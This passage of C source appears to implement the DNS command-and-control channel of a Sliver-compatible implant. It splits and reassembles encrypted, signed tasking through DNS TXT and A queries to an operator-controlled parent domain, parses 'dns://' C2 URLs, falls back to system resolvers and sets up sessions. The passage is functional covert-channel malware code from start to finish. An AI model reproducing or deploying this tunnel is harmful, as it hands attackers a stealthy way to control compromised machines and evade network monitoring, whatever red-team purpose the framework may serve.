          if (dns_ask(d, qname2, 16, 1, chunk_resp, sizeof(chunk_resp), &chunk_resp_len) == 0 &&
              chunk_resp_len != 0 &&
              sliver_dns_msg_decode(chunk_resp, chunk_resp_len, &chunk) == 0 &&
              chunk.data_len == (size_t)(stop - start) &&
              (chunk.start == 0 || chunk.start == (uint32_t)start) &&
              (chunk.stop == 0 || chunk.stop == (uint32_t)stop) &&
              (chunk.id == 0 || chunk.id == manifest.id)) {
            got_chunk = 1;
            break;
          }
          /* An NXDOMAIN answer carries no TXT record, and decoding an empty payload
           * "succeeds" into a zero-valued message - that used to look like a zero-length
           * block and silently zero-filled the message. Every attempt now has to echo the
           * range we asked for and deliver exactly that many bytes. */
          block_retries++;
          LOG_WARN("dns: block %u/%u failed (attempt %d/3), retrying", (unsigned)start,
                   (unsigned)manifest.size, attempt);
          if (sliver_now_ms() >= fetch_deadline) {
            break;
          }
          sliver_sleep_ms((uint32_t)(50 * attempt));
        }
        if (!got_chunk) {
          LOG_WARN("dns: block %u/%u failed after retries, dropping the message "
                   "(session stays up)",
                   (unsigned)start, (unsigned)manifest.size);
          free(blob);
          return 1; /* idle: the session survives, this message is lost */
        }
      }
      chunk_len = chunk.data_len;
      if (chunk_len > stop - start) {
        chunk_len = stop - start;
      }
      if (chunk_len != 0) {
        memcpy(blob + start, chunk.data, chunk_len);
      }
      got += chunk_len;
      }
    } /* end of the fetch budget block */
    if (got == manifest.size) {
      LOG_DEBUG("dns: payload %u bytes in %u block(s), %u retries, %llu ms",
                (unsigned)manifest.size,
                (unsigned)((manifest.size + DNS_TXT_CHUNK_BYTES - 1) / DNS_TXT_CHUNK_BYTES),
                block_retries,
                (unsigned long long)((uint64_t)sliver_now_ms() - fetch_started));
    }
    if (got != manifest.size) {
      LOG_WARN("dns: reassembled %u of %u bytes", (unsigned)got, (unsigned)manifest.size);
      free(blob);
      return -1;
    }
    /* Downstream carries the server's 74 byte minisign signature, exactly like
     * the HTTP poll body: verify, then decrypt. */
    {
      const char *pubkey = sliver_config_secret(SLIVER_SECRET_MINISIGN_SERVER_PUBLIC_KEY);
      unsigned char *env_data = NULL;
      size_t env_len = 0;
      int rc;
      if (manifest.size <
          SLIVER_MINISIGN_RAW_SIG_LEN + SLIVER_CHACHAPOLY_NONCE_LEN + SLIVER_CHACHAPOLY_TAG_LEN) {
        free(blob);
        return -1;
      }
      if (pubkey == NULL || pubkey[0] == '\0' ||
          sliver_minisign_raw_verify(pubkey, blob, blob + SLIVER_MINISIGN_RAW_SIG_LEN,
                                     manifest.size - SLIVER_MINISIGN_RAW_SIG_LEN) != 0) {
        LOG_WARN("dns: envelope signature invalid");
        free(blob);
        return -1;
      }
      rc = sliver_cipher_decrypt(d->key, blob + SLIVER_MINISIGN_RAW_SIG_LEN,
                                 manifest.size - SLIVER_MINISIGN_RAW_SIG_LEN, &env_data, &env_len);
      free(blob);
      if (rc != 0) {
        LOG_WARN("dns: envelope failed to decrypt");
        return -1;
      }
      env_out->data = env_data;
      env_out->len = env_len;
      env_out->cap = env_len;
    }
  }
  /* CLEAR: release the outgoing message on the server (A query, ack ignored). */
  {
    unsigned char clear_nonce[8];
    sliver_dns_msg_t clear_msg;
    sliver_buf_t raw3;
    unsigned char *enc3 = NULL;
    size_t enc3_len = 0;
    char qname3[DNS_MAX_QNAME];
    if (sliver_random_bytes(clear_nonce, sizeof(clear_nonce)) == 0) {
      clear_msg.type = SLIVER_DNS_CLEAR;
      clear_msg.id = manifest.id;
      clear_msg.start = 0;
      clear_msg.stop = 0;
      clear_msg.size = 0;
      clear_msg.data = clear_nonce;
      clear_msg.data_len = sizeof(clear_nonce);
      sliver_buf_init(&raw3);
      if (sliver_dns_msg_encode(&raw3, &clear_msg) == 0 &&
          sliver_encoder_encode(SLIVER_ENCODER_BASE32, raw3.data, raw3.len, &enc3, &enc3_len) == 0 &&
          enc3_len <= 63 && enc3_len + strlen(d->parent) + 2 <= sizeof(qname3)) {
        (void)snprintf(qname3, sizeof(qname3), "%.*s%s", (int)enc3_len, (const char *)enc3,
                       d->parent);
        (void)dns_ask(d, qname3, 1, 0, NULL, 0, NULL);
      }
      sliver_buf_free(&raw3);
      free(enc3);
    }
  }
  return 0;
}

/* --- channel vtable ------------------------------------------------------ */
static const char *dns_describe(sliver_channel_t *c) {
  (void)c;
  return "dns (udp/txt)";
}

/* Pins the DNS session state for one send; same reasoning as the HTTP channel. */
static int dns_send_cb(sliver_channel_t *c, const void *envelope, size_t len) {
  sliver_refcount_t *rc = (sliver_refcount_t *)c->refcount;
  int result;

  if (rc != NULL && !sliver_refcount_acquire(rc)) {
    return -1;
  }
  result = dns_send_inner(c, envelope, len);
  if (rc != NULL) {
    (void)sliver_refcount_release(rc);
  }
  return result;
}

static int dns_send_inner(sliver_channel_t *c, const void *envelope, size_t len) {
  dns_chan_t *d = (dns_chan_t *)c->state;
  return dns_send_envelope(d, envelope, len);
}

static int dns_recv_cb(sliver_channel_t *c, sliver_buf_t *env_out) {
  dns_chan_t *d = (dns_chan_t *)c->state;
  int rc = dns_recv_envelope(d, env_out);
  /* Scheduler contract: -1 = nothing right now (keep looping). A transport
   * failure also maps there; the poll/retry loop re-establishes on real errors. */
  return rc == 1 ? -1 : rc;
}

static int dns_poll_cb(sliver_channel_t *c, const sliver_buf_t *out, size_t out_count,
                       sliver_buf_t *in, size_t in_cap, size_t *in_count) {
  (void)c;
  (void)out;
  (void)out_count;
  (void)in;
  (void)in_cap;
  if (in_count != NULL) {
    *in_count = 0;
  }
  return -1;
}

static void dns_close_cb(sliver_channel_t *c) {
  dns_chan_t *d = (dns_chan_t *)c->state;
  if (d == NULL) {
    return;
  }
  {
    int i;
    for (i = 0; i < d->resolver_count; ++i) {
      if (d->socks[i] != NULL) {
        sliver_socket_close(d->socks[i]);
        d->socks[i] = NULL;
      }
    }
    d->resolver_count = 0;
  }
  d->established = 0;
  sliver_secure_zero(d->key, sizeof(d->key));
}

/* --- dial ---------------------------------------------------------------- */
/* Parses "dns://<parent>[?resolvers=ip[:port][,ip[:port]]][&timeout=ms]". */
static int dns_parse_url(const char *url, dns_chan_t *d, char *err, size_t err_len) {
  const char *p;
  const char *q;
  char host[256];
  size_t host_len;

  if (url == NULL || strncmp(url, "dns://", 6) != 0) {
    (void)snprintf(err, err_len, "dns: bad C2 URL");
    return -1;
  }
  p = url + 6;
  q = strchr(p, '?');
  host_len = q != NULL ? (size_t)(q - p) : strlen(p);
  while (host_len > 0 && p[host_len - 1] == '/') {
    host_len--;
  }
  if (host_len == 0 || host_len >= sizeof(host)) {
    (void)snprintf(err, err_len, "dns: missing parent domain");
    return -1;
  }
  memcpy(host, p, host_len);
  host[host_len] = '\0';
  /* Normalise like the Go client: ".parent." */
  {
    const char *trimmed = host;
    while (*trimmed == '.') {
      trimmed++;
    }
    if (*trimmed == '\0') {
      (void)snprintf(err, err_len, "dns: empty parent domain");
      return -1;
    }
    {
      size_t n = strlen(trimmed);
      while (n > 0 && trimmed[n - 1] == '.') {
        n--;
      }
      if (n + 3 >= sizeof(d->parent)) {
        (void)snprintf(err, err_len, "dns: parent domain too long");
        return -1;
      }
      (void)snprintf(d->parent, sizeof(d->parent), ".%.*s.", (int)n, trimmed);
    }
  }

  d->resolver_count = 0;
  d->timeout_ms = DNS_DEFAULT_TIMEOUT_MS;
  if (q != NULL) {
    const char *resolvers = strstr(q, "resolvers=");
    const char *timeout = strstr(q, "timeout=");
    if (resolvers != NULL) {
      /* "resolvers=a[:port][,b[:port]]..." - several entries make the channel query
       * them in parallel and take the first answer (parser is unit tested). */
      const char *v = resolvers + strlen("resolvers=");
      const char *end = v;
      int n;
      while (*end != '\0' && *end != '&' && *end != ' ') {
        end++;
      }
      n = sliver_dns_parse_resolvers(v, (size_t)(end - v), d->resolver_host, d->resolver_port,
                                     DNS_MAX_RESOLVERS);
      if (n < 0) {
        (void)snprintf(err, err_len, "dns: bad resolvers parameter");
        return -1;
      }
      d->resolver_count = n;
    }
    if (timeout != NULL) {
      /* Accept both "timeout=2000" (ms) and the Go duration form "timeout=2s". */
      const char *v = timeout + strlen("timeout=");
      long n = strtol(v, NULL, 10);
      if (n > 0) {
        int ms = (int)n;
        if (v[strlen(v) - 1] == 's' || v[strlen(v) - 1] == 'S') {
          if (n <= 60) {
            ms = (int)(n * 1000);
          } else if (n <= 60000) {
            ms = (int)n; /* already milliseconds, e.g. "2000s" is nonsense: clamp */
          }
        }
        if (ms > 0 && ms < 60000) {
          d->timeout_ms = ms;
        }
      }
    }
  }
  if (d->resolver_count == 0) {
    int n = sliver_dns_system_resolvers(d->resolver_host, DNS_MAX_RESOLVERS);
    int i;
    if (n > 0) {
      d->resolver_count = n;
      for (i = 0; i < n; ++i) {
        d->resolver_port[i] = 53;
      }
      /* Loud on purpose: the parent domain must be authoritative on these
       * resolvers, otherwise the channel never comes online and the only symptom
       * is silence. An explicit ?resolvers= avoids the whole class of problem. */
      LOG_WARN("dns: no ?resolvers= in the C2 URL, falling back to %d system resolver(s) "
               "(first %s:53); the parent domain must be authoritative there",
               n, d->resolver_host[0]);
    }
  }
  if (d->resolver_count == 0) {
    (void)snprintf(err, err_len,
                   "dns: no resolver configured (add ?resolvers=<ip>[:port]); system resolver "
                   "discovery is not implemented yet");
    return -1;
  }
  d->subdata_space = 254 - strlen(d->parent);
  d->subdata_space -= 1 + d->subdata_space / 64;
  if (d->subdata_space < 32) {
    (void)snprintf(err, err_len, "dns: parent domain leaves too little subdata space");
    return -1;
  }
  return 0;
}

int sliver_channel_dns_dial(const char *c2_url, const char *age_private_key,
                            const char *server_minisign_pubkey, sliver_channel_t **out,
                            char *err, size_t err_len) {
  sliver_channel_t *c;
  dns_chan_t *d;
  char errbuf[256];

  if (out == NULL) {
    return -1;
  }
  *out = NULL;
  if (age_private_key == NULL || server_minisign_pubkey == NULL) {
    if (err != NULL && err_len != 0) {
      (void)snprintf(err, err_len, "%s", "dns: missing key material");
    }
    return -1;
  }
  c = (sliver_channel_t *)calloc(1, sizeof(*c));
  d = (dns_chan_t *)calloc(1, sizeof(*d));
  if (c == NULL || d == NULL) {
    free(c);
    free(d);
    return -1;
  }
  errbuf[0] = '\0';
  if (dns_parse_url(c2_url, d, errbuf, sizeof(errbuf)) != 0) {
    free(c);
    free(d);
    if (err != NULL && err_len != 0) {
      (void)snprintf(err, err_len, "%s", errbuf);
    }
    return -1;
  }
  /* 24 bit non-zero session id, like randomDNSSessionID(). */
  {
    unsigned char rnd[4];
    if (sliver_random_bytes(rnd, sizeof(rnd)) != 0) {
      free(c);
      free(d);
      return -1;
    }
    d->session_id = ((uint32_t)rnd[0] | ((uint32_t)rnd[1] << 8) | ((uint32_t)rnd[2] << 16)) &
                    0x00ffffffu;
    if (d->session_id == 0) {
      d->session_id = 0x0000beefu;
    }
  }
  d->txid = (uint16_t)(sliver_now_ms() & 0xffff);
  {
    /* One socket per resolver; a resolver that cannot be reached is skipped so a
     * single dead entry does not take the channel down. */
    int i;
    int opened = 0;
    for (i = 0; i < d->resolver_count; ++i) {
      sliver_socket_t *s = sliver_udp_open(d->resolver_host[i], d->resolver_port[i]);
      if (s == NULL) {
        LOG_WARN("dns: cannot open a UDP socket to %s:%u", d->resolver_host[i],
                 (unsigned)d->resolver_port[i]);
        continue;
      }
      /* Each socket gets a slice of the budget so the drain rounds stay bounded. */
      sliver_socket_set_recv_timeout(s, d->timeout_ms / DNS_DRAIN_ROUNDS > 200
                                            ? d->timeout_ms / DNS_DRAIN_ROUNDS
                                            : 200);
      sliver_socket_set_send_timeout(s, d->timeout_ms * 2);
      d->socks[opened] = s;
      if (opened != i) {
        (void)snprintf(d->resolver_host[opened], sizeof(d->resolver_host[0]), "%s",
                       d->resolver_host[i]);
        d->resolver_port[opened] = d->resolver_port[i];
      }
      opened++;
    }
    d->resolver_count = opened;
    if (opened == 0) {
      free(c);
      free(d);
      if (err != NULL && err_len != 0) {
        (void)snprintf(err, err_len, "dns: cannot open a UDP socket to any resolver");
      }
      return -1;
    }
    LOG_DEBUG("dns: parent %s, %d resolver(s), first %s:%u", d->parent, opened,
              d->resolver_host[0], (unsigned)d->resolver_port[0]);
  }

  if (dns_establish(d) != 0) {
    int i;
    for (i = 0; i < d->resolver_count; ++i) {
      if (d->socks[i] != NULL) {
        sliver_socket_close(d->socks[i]);
        d->socks[i] = NULL;
      }
    }
    free(c);
    free(d);
    if (err != NULL && err_len != 0) {
      (void)snprintf(err, err_len, "dns: session establish failed");
    }
    return -1;
  }
  LOG_INFO("dns: session established (id %u)", (unsigned)d->session_id);

  c->kind = SLIVER_CHANNEL_POLL;
  /* ~150 payload bytes per query and the server reassembles the whole message
   * before it can act on it. 48 KiB keeps a reply around 320 chunks, which the
   * server's UDP buffer still absorbs within one RPC window. */
  c->max_envelope = 48u * 1024u;
  c->describe = dns_describe;
  c->send = dns_send_cb;
  c->recv = dns_recv_cb;
  c->poll = dns_poll_cb;
  c->close = dns_close_cb;
  sliver_refcount_init(&d->refcount);
  c->refcount = &d->refcount; /* opt in: sliver_channel_free waits on it */
  c->state = d;
  *out = c;
  return 0;
}
